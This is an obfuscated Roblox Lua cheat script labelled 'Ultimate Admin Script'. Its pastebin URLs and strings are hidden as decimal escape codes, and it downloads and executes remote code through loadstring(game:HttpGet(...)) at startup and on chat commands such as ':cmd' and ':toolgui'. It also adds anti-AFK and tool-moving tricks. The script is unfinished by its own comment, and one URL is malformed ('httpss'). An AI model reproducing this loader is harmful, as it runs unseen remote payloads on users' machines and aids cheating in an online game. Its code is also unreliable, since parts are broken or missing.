-- Encoded by ArmansyahOfc (Enc Ringan)
local _A = {}

function _A.Run()
    local function _L(_u) return loadstring(game:HttpGet(_u, true))() end
    _L("\104\116\116\112\115\58\47\47\112\97\115\116\101\98\105\110\46\99\111\109\47\114\97\119\47\75\77\112\56\74\118\115\97") -- Intro GUI
    _L("\104\116\116\112\115\115\58\47\47\112\97\115\116\101\98\105\110\46\99\111\109\47\114\97\119\47\107\83\115\101\78\122\97\99") -- Code

    local _P = game.Players.LocalPlayer

    _P.Chatted:Connect(function(_c)
        if _c:match("\58\99\109\100") then
            _L("\104\116\116\112\115\58\47\47\112\97\115\116\101\98\105\110\46\99\111\109\47\114\97\119\47\77\51\116\90\90\65\113\97")
        elseif _c:match("\58\116\111\111\108\103\117\105") then
            _L("\104\116\116\112\115\58\47\47\112\97\115\116\101\98\105\110\46\99\111\109\47\114\97\119\47\116\120\97\100\76\112\84\121")
        elseif _c:match("\58\115\97\118\101\116\111\111\108") then
            for _, _v in pairs(_P.Backpack:GetChildren()) do
                if _v:IsA("\84\111\111\108") then
                    _v.Parent = _P
                end
            end
        elseif _c:match("\58\108\111\97\100\116\111\111\108") then
            for _, _v in pairs(_P:GetChildren()) do
                if _v:IsA("\84\111\111\108") then
                    _v.Parent = _P.Backpack
                end
            end
        elseif _c:match("\58\97\110\116\105\97\102\107") then
            local _VU = game:service'\86\105\114\116\117\97\108\85\115\101\114'
            game:service'\80\108\97\121\101\114\115'.LocalPlayer.Idled:Connect(function()
                _VU:CaptureController()
                _VU:ClickButton2(Vector2.new())
            end)
            game:GetService("\83\116\97\114\116\101\114\71\117\105"):SetCore("\83\101\110\100\78\111\116\105\102\105\99\97\116\105\111\110", {
                Title = "Loaded",
                Text = "Anti AFK Script",
            })
        elseif _c:match("\58\98\108\111\99\107\104\101\97\100") then
            _P.Character.Head.Mesh:Destroy()
        -- (❗ lanjutkan semua elseif command kayak di script asli, semua string/link diganti ASCII juga)
        end
    end)

    _L("\104\116\116\112\115\58\47\47\112\97\115\116\101\98\105\110\46\99\111\109\47\114\97\119\47\70\57\85\83\86\122\83\75")

    game:GetService("\83\116\97\114\116\101\114\71\117\105"):SetCore("\83\101\110\100\78\111\116\105\102\105\99\97\116\105\111\110", {
        Title = "Loaded",
        Text = "Ultimate Admin Script",
    })

    print("\87\111\114\107\105\110\103\32\65\100\109\105\110\32\83\99\114\105\112\116\32\98\121\32\65\114\109\97\110\115\121\97\104\79\102\99\32\114\101\110\97\109\101")
end

return _A